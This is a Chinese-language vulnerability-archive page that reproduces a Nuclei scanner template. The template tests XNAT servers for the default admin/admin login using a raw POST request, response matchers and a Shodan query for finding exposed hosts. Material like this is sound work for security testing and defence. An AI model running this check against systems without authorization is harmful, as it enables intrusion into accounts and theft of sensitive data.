---
title: 'xnat-default-login: XNAT - Default Login'
cve: ''
severity: 高危
type: ''
vendor: xnat
product: XNAT
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xnat/xnat-default-login.yaml
biupoc_url: https://poc.biu.life/ti/0B2E0VXb-84tRLpMpYzeRp6fqKz7060JKTG5UkiW8BNQUDq7GCyQ0nFrrhRKj-7ObZhIuTHOR_s0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xnat/xnat-default-login.yaml
- https://s4e.io/tools/xnat-default-login-scanner
- https://wiki.xnat.org/documentation/xnat-setup-first-time-configuration
- https://github.com/projectdiscovery/nuclei-templates
---

# xnat-default-login: XNAT - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0B2E0VXb-84tRLpMpYzeRp6fqKz7060JKTG5UkiW8BNQUDq7GCyQ0nFrrhRKj-7ObZhIuTHOR_s0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：XNAT
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

XNAT contains an admin default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: xnat-default-login

info:
  name: XNAT - Default Login
  author: 0x_Akoko
  severity: high
  description: XNAT contains an admin default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://wiki.xnat.org/documentation/xnat-administration/xnat-setup-first-time-configuration#:~:text=Log%20in%20with%20the%20username%20admin%20and%20password%20admin
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:xnat:xnat:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"XNAT"
    product: xnat
    vendor: xnat
  tags: default-login,xnat,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login_method=localdb&username={{username}}&password={{password}}&login=&XNAT_CSRF=

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "app/template/Index.vm?login=true"
          - "JSESSIONID"
        condition: and

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100fb8cc93ee7206153c5d6165230fd20326ccb4a2ccbd2fbc91bbfb7d8918000d3022100fcd305686e6d18ff36a1a0afc3e229900fa77b4edbde12f865c187780a6b6b2a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xnat-default-login-xnat-default-login.yaml`](../../pocs/2025/2025_xnat-default-login-xnat-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xnat/xnat-default-login.yaml
- https://s4e.io/tools/xnat-default-login-scanner
- https://wiki.xnat.org/documentation/xnat-setup-first-time-configuration
- https://github.com/projectdiscovery/nuclei-templates
